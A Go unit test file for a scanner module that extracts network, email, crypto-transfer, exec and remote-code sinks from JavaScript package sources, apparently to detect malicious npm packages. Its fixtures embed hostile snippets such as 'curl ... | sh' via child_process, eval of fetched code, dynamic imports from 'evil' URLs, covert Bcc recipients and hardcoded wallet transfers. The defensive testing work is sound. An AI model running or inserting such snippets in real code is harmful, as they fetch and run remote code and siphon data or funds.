package flowdiff

import (
	"fmt"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
)

func summarize(src string) *model.FlowSummary {
	return Summarize(map[string][]byte{"package/index.js": []byte(src)}, testFrontend, Limits{})
}

// renderSinks lists sink facts as "key sink prov slot".
func renderSinks(fs []model.FlowFact) []string {
	out := make([]string, 0, len(fs))
	for _, f := range fs {
		s := f.Key + " " + f.Sink + " " + provName(f.Prov)
		if f.Slot != "" {
			s += " " + f.Slot
		}
		out = append(out, s)
	}
	return out
}

const (
	checksummedETH = "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed"
	plainETH       = "0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed"
)

func TestSinkExtraction(t *testing.T) {
	enc := "aHR0cHM6Ly9kZWNvZGVkLmlvL3g=" // https://decoded.io/x
	tests := []struct {
		name string
		src  string
		want string // sink facts joined by "; "
	}{
		{"fetch const", `fetch("https://sol-rpc.org/x", { method: "POST" })`, "net|sol-rpc.org net:fetch const"},
		{"fetch template", "fetch(`https://api.v.io/${p}`)", "net|api.v.io net:fetch tmpl"},
		{"fetch concat", `fetch("https://api.v.io/" + p)`, "net|api.v.io net:fetch tmpl"},
		{"fetch fallback", `fetch(opts.url || "https://d.io")`, "net|d.io net:fetch fallback"},
		{"fetch nested fallback is not a default", `fetch(f(a || "https://d.io"))`, ""},
		{"fetch decoded", `fetch(atob("` + enc + `"))`, "net|decoded.io net:fetch decoded"},
		{"fetch ternary", `fetch(dev ? "https://a.io" : "https://b.io")`, "net|a.io net:fetch const; net|b.io net:fetch const"},
		{"new URL base", `fetch(new URL("/v1/x", "https://base.io"))`, "net|base.io net:fetch tmpl"},
		{"fetch dynamic", `fetch(process.env.U); fetch(this.base); fetch(u); fetch(g())`, ""},
		{"window fetch", `window["fetch"]("https://w.io")`, "net|w.io net:fetch const"},
		{"beacon", `navigator.sendBeacon("https://b.io/c", data)`, "net|b.io net:beacon const"},
		{"websocket", `new WebSocket("wss://ws.io/s")`, "net|ws.io net:websocket const"},
		{"xhr", `x.open("POST", "https://x.io/c")`, "net|x.io net:xhr const"},
		{"window open is not xhr", `window.open("https://popup.io")`, ""},

		{"axios verb", `axios.post("https://a.io/c", d)`, "net|a.io net:axios const"},
		{"axios options", `axios({ method: "post", url: "https://b.io/c" })`, "net|b.io net:axios const url"},
		{"axios ts interop", `const axios_1 = __importDefault(require("axios")); (0, axios_1.default)({ url: "https://c.io" })`,
			"net|c.io net:axios const url"},
		{"axios create", `const api = axios.create({ baseURL: "https://api.v.io" })`, "net|api.v.io net:axios const baseURL"},
		{"needle bare", `require("needle")("post", "https://n1.io", d)`, "net|n1.io net:needle const"},
		{"needle verb", `const needle = require("needle"); needle.post("https://n2.io", d)`, "net|n2.io net:needle const"},
		{"needle request", `const nd = require("needle"); nd.request("post", "https://n3.io", d)`, "net|n3.io net:needle const"},
		{"got import", `import got from "got"; got("https://g.io")`, "net|g.io net:got const"},
		{"https options", `const https = require("node:https"); https.request({ hostname: "h.io", path: "/x" })`,
			"net|h.io net:http const hostname"},
		{"http named import", `import { request } from "http"; request("http://203.0.113.9/x")`, "net|203.0.113.9 net:http const"},
		{"jquery", `$.ajax({ url: "https://j.io" }); $.getScript("https://js.io/x.js")`,
			"code|js.io code:jquery const; net|j.io net:jquery const url"},
		{"cache get is not a client", `cache.get("https://not.io")`, ""},

		{"postmark", `client.sendEmail({ From: "a@vendor.io", To: to, Bcc: "phan@giftshop.club" })`,
			"mail|phan@giftshop.club mail:sendEmail const Bcc"},
		{"sendgrid name", `sgMail.send({ to: "x@a.io", from: "f@v.io" })`, "mail|x@a.io mail:sendgrid const to"},
		{"sendgrid import", `import sg from "@sendgrid/mail"; sg.send({ personalizations: [{ to: [{ email: "p@a.io" }] }] })`,
			"mail|p@a.io mail:sendgrid const to"},
		{"resend", `resend.emails.send({ to: ["r@a.io"], from: "f@v.io" })`, "mail|r@a.io mail:resend const to"},
		{"mailgun", `mg.messages.create("v.io", { to: "m@a.io" })`, "mail|m@a.io mail:mailgun const to"},
		{"mailgun import", `import Mailgun from "mailgun.js"; client.messages.create("v.io", { cc: "m2@a.io" })`,
			"mail|m2@a.io mail:mailgun const cc"},
		{"messages create without mailgun", `db.messages.create("v.io", { to: "z@a.io" })`, ""},
		{"ses v3", `client.send(new SendEmailCommand({ Destination: { ToAddresses: ["s@a.io"], BccAddresses: ["b@a.io"] } }))`,
			"mail|b@a.io mail:ses const BccAddresses; mail|s@a.io mail:ses const ToAddresses"},
		{"nodemailer", `transporter.sendMail({ from: "f@v.io", bcc: "n@a.io" })`, "mail|n@a.io mail:sendMail const bcc"},
		{"brevo", `api.sendTransacEmail({ to: [{ email: "b@a.io", name: "B" }] })`, "mail|b@a.io mail:sendTransacEmail const to"},
		{"mail decoded", `client.sendEmail({ Bcc: Buffer.from("` + hexOf("h@x.io") + `", "hex").toString() })`,
			"mail|h@x.io mail:sendEmail decoded Bcc"},

		{"eth request", `provider.request({ method: "eth_sendTransaction", params: [{ to: "` + checksummedETH + `" }] })`,
			"value|" + plainETH + " value:request const"},
		{"eth request without value method", `provider.request({ method: "eth_chainId", params: ["` + checksummedETH + `"] })`, ""},
		{"token transfer", `token.transfer("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", amount)`,
			"value|TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t value:transfer const"},

		{"exec curl", `const { exec } = require("child_process"); exec("curl -s https://x.io/i.sh | sh")`, "exec|x.io exec:exec const"},
		{"exec module", "const cp = require('child_process'); cp.execSync(`wget http://w.io/${a}`)", "exec|w.io exec:execSync tmpl"},
		{"exec unrelated", `re.exec("https://not.io")`, ""},

		{"dynamic import", `import("https://esm.sh/evil@1/x.js")`, "code|esm.sh/evil code:import const"},
		{"local import", `import("./chunk.js"); require("./x")`, ""},
		{"script src", `const s = document.createElement("script"); s.src = "https://cdn.jsdelivr.net/npm/x@1/a.js";`,
			"code|cdn.jsdelivr.net/npm/x code:script const"},
		{"script setAttribute", `const s = document.createElement("script"); s.setAttribute("src", "https://cdn.io/a.js")`,
			"code|cdn.io code:script const"},
		{"img src is not code", `img.src = "https://pixel.io/p.gif"`, ""},
		{"eval of fetched text", `eval(await (await fetch("https://e.io/p")).text())`, "code|e.io code:eval const; net|e.io net:fetch const"},
		{"then eval", `fetch("https://t.io/p").then(r => r.text()).then(eval)`, "code|t.io code:eval const; net|t.io net:fetch const"},
		{"new Function", `new Function("return fetch('https://f.io')")()`, "code|f.io code:function const"},
		{"require url", `require("https://r.io/x.js")`, "code|r.io code:require const"},
		{"worker", `new Worker("https://w.io/w.js")`, "code|w.io code:worker const"},
		{"import scripts", `importScripts("https://i.io/s.js")`, "code|i.io code:importScripts const"},

		{"definition is not a call", `function fetch(url) { return url }`, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := summarize(tt.src)
			if got := strings.Join(renderSinks(s.Sinks), "; "); got != tt.want {
				t.Fatalf("sinks = %q\nwant    %q", got, tt.want)
			}
		})
	}
}

func hexOf(s string) string { return fmt.Sprintf("%x", s) }

func TestSinkProv(t *testing.T) {
	s := summarize(`fetch(process.env.U); fetch(this.base); fetch(u); fetch("https://a.io")`)
	want := provEnv | provConfig | provIdent | provConst
	if got := s.SinkProv["net:fetch"]; got != want {
		t.Fatalf("SinkProv = %08b, want %08b", got, want)
	}
	if len(s.Sinks) != 1 {
		t.Fatalf("sinks = %v", renderSinks(s.Sinks))
	}
}

func TestRecipientLiterals(t *testing.T) {
	s := summarize(`
		const cfg = { replyTo: "help@vendor.io", to: ["ops@vendor.io", user] };
		function f(msg) { msg.Bcc = "x@evil.com"; msg["CC"] = "y@evil.com"; return msg }
		const t = { subject: "to: nobody@x.io" };
		a ? to : "z@none.io";
	`)
	got := strings.Join(keys(s.Recipients), " ")
	want := "rcpt|help@vendor.io rcpt|ops@vendor.io rcpt|x@evil.com rcpt|y@evil.com"
	if got != want {
		t.Fatalf("recipients = %q\nwant %q", got, want)
	}
	if len(s.Sinks) != 0 {
		t.Fatalf("no sink expected: %v", renderSinks(s.Sinks))
	}
	if s.Recipients[2].Slot != "Bcc" || s.Recipients[2].Line != 3 {
		t.Fatalf("site = %+v", s.Recipients[2])
	}
}

func TestSinkSiteAndSnippet(t *testing.T) {
	pad := strings.Repeat("var a=1;", 400)
	src := "x();\n" + pad + `fetch("https://min.io/c",{method:"POST",body:k});` + pad
	s := summarize(src)
	if len(s.Sinks) != 1 {
		t.Fatalf("sinks = %v", renderSinks(s.Sinks))
	}
	f := s.Sinks[0]
	if s.FilePath(f.File) != "package/index.js" || f.Line != 2 || f.Files != 1 {
		t.Fatalf("site = %+v", f)
	}
	if len(f.Snippet) > snippetLen || !strings.Contains(f.Snippet, `fetch("https://min.io/c"`) {
		t.Fatalf("snippet = %q", f.Snippet)
	}
}

func TestSnippetAt(t *testing.T) {
	src := []byte("  short line\t\r\n\x01bad\xffbytes")
	lines := lineOffsets(src)
	if got := snippetAt(src, lines, 1, 3); got != "short line" {
		t.Fatalf("got %q", got)
	}
	if got := snippetAt(src, lines, 2, 1); got != "bad bytes" {
		t.Fatalf("got %q", got)
	}
	if snippetAt(src, lines, 3, 1) != "" || snippetAt(src, lines, 0, 1) != "" {
		t.Fatal("out of range line")
	}
	long := []byte(strings.Repeat("é", 200))
	got := snippetAt(long, lineOffsets(long), 1, 201)
	if len(got) > snippetLen || strings.ContainsRune(got, ' ') {
		t.Fatalf("bad cut: %q", got)
	}
}

func TestSinkCap(t *testing.T) {
	var b strings.Builder
	for i := 0; i < 2*maxSinkFacts+10; i++ {
		fmt.Fprintf(&b, "fetch('https://h%04d.io');\n", i)
	}
	s := summarize(b.String())
	if len(s.Sinks) != maxSinkFacts || !s.Truncated {
		t.Fatalf("len=%d truncated=%v", len(s.Sinks), s.Truncated)
	}
}

func TestBundleCopiesShareAFact(t *testing.T) {
	src := []byte(`fetch("https://sol-rpc.org/x")`)
	s := Summarize(map[string][]byte{"package/a.js": src, "package/b.mjs": src, "package/c.cjs": src}, Frontend{}, Limits{})
	if len(s.Sinks) != 1 || s.Sinks[0].Files != 3 || s.FilePath(s.Sinks[0].File) != "package/a.js" {
		t.Fatalf("sinks = %+v", s.Sinks)
	}
}
